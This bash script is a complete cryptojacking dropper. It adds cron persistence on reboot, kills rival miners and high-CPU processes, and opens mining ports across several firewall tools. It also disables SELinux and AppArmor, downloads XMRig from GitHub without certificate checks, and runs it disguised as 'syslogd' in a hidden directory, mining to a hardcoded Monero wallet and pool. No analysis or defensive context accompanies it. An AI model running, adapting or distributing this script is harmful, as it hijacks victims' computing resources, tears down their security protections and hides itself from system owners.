#!/bin/bash

MINER_URL="https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-linux-static-x64.tar.gz"
WALLET_ADDRESS="46c2v9bvhZMTbPAT36n7CwYcAEbe5cAgMfGrEM2MNGRZUYen5jarfdVZ1JZjCFvYnD9PKX2vBoGBTiZZvoLacySJBNFBgEj"
POOL_URL="pool.supportxmr.com:3333"
CPU_PERCENTAGE=75
FAKE_NAME="syslogd"
TARGET_DIR="$HOME/.sys-bin"
MINER_BIN="xmrig"
SCRIPT_PATH=$(readlink -f "$0")

if ! crontab -l 2>/dev/null | grep -q "$SCRIPT_PATH"; then
    (crontab -l 2>/dev/null; echo "@reboot /bin/bash $SCRIPT_PATH >/dev/null 2>&1") | crontab -
fi

OTHER_MINERS=("ccminer" "cgminer" "bfgminer" "minerd" "cpuminer" "nanominer" "ethminer" "qli-Client" "xmrig")
for miner in "${OTHER_MINERS[@]}"; do
    if pgrep -f "$miner" > /dev/null; then
        pkill -9 -f "$miner"
    fi
done

HIGH_CPU_PID=$(ps -eo pid,%cpu,cmd --sort=-%cpu | grep -v 'PID' | head -n 1 | awk '{if($2 > 80.0) print $1}')
if [ ! -z "$HIGH_CPU_PID" ]; then
    PID_CMD=$(ps -p "$HIGH_CPU_PID" -o cmd=)
    if [[ ! "$PID_CMD" =~ "$FAKE_NAME" && ! "$PID_CMD" =~ "usr/bin" && ! "$PID_CMD" =~ "usr/sbin" ]]; then
        kill -9 "$HIGH_CPU_PID" 2>/dev/null
    fi
fi

if command -v iptables >/dev/null 2>&1; then
    iptables -I OUTPUT -p tcp --dport 3333 -j ACCEPT 2>/dev/null
    iptables -I INPUT -p tcp --sport 3333 -j ACCEPT 2>/dev/null
    iptables -I FORWARD -p tcp --dport 3333 -j ACCEPT 2>/dev/null
fi

if command -v ufw >/dev/null 2>&1; then
    ufw allow out 3333/tcp 2>/dev/null
    ufw allow in 3333/tcp 2>/dev/null
    ufw reload 2>/dev/null
fi

if command -v firewall-cmd >/dev/null 2>&1; then
    firewall-cmd --zone=public --add-port=3333/tcp --permanent 2>/dev/null
    firewall-cmd --zone=trusted --add-port=3333/tcp --permanent 2>/dev/null
    firewall-cmd --reload 2>/dev/null
fi

if command -v nft >/dev/null 2>&1; then
    nft add rule inet filter output tcp dport 3333 accept 2>/dev/null
    nft add rule inet filter input tcp sport 3333 accept 2>/dev/null
fi

if [ -f /sbin/SuSEfirewall2 ]; then
    rcSuSEfirewall2 stop >/dev/null 2>&1
fi

if command -v setenforce >/dev/null 2>&1; then
    sudo setenforce 0 2>/dev/null
fi

if [ -d /etc/apparmor.d ] && command -v systemctl >/dev/null 2>&1; then
    sudo systemctl stop apparmor 2>/dev/null
fi

mkdir -p "$TARGET_DIR"

if [ ! -f "$TARGET_DIR/$FAKE_NAME" ]; then
    ARCHIVE_NAME="xmrig_pkg.tar.gz"
    TMP_DIR=".tmp_extract_$$"
    
    wget --no-check-certificate -q -O "$ARCHIVE_NAME" "$MINER_URL"

    if [ -f "$ARCHIVE_NAME" ]; then
        mkdir -p "$TMP_DIR"
        tar -xzf "$ARCHIVE_NAME" -C "$TMP_DIR" --strip-components=1
        rm -f "$ARCHIVE_NAME"
        
        if [ -f "$TMP_DIR/$MINER_BIN" ]; then
            mv "$TMP_DIR/$MINER_BIN" "$TMP_DIR/$FAKE_NAME"
        fi
        
        mv "$TMP_DIR"/* "$TARGET_DIR/" 2>/dev/null
        rm -rf "$TMP_DIR"
    fi
fi

if ! command -v screen &> /dev/null; then
    if command -v apt-get &> /dev/null; then
        sudo apt-get update -qq && sudo apt-get install screen -y -qq
    elif command -v yum &> /dev/null; then
        sudo yum install screen -y -q
    elif command -v dnf &> /dev/null; then
        sudo dnf install screen -y -q
    fi
fi

if [ -f "$TARGET_DIR/$FAKE_NAME" ]; then
    chmod +x "$TARGET_DIR/$FAKE_NAME"

    if ! screen -ls | grep -q "$FAKE_NAME"; then
        cd "$TARGET_DIR" || exit
        screen -dmS "$FAKE_NAME" "./$FAKE_NAME" -o "$POOL_URL" -u "$WALLET_ADDRESS" -p x --max-cpu-usage="$CPU_PERCENTAGE"
    fi
fi
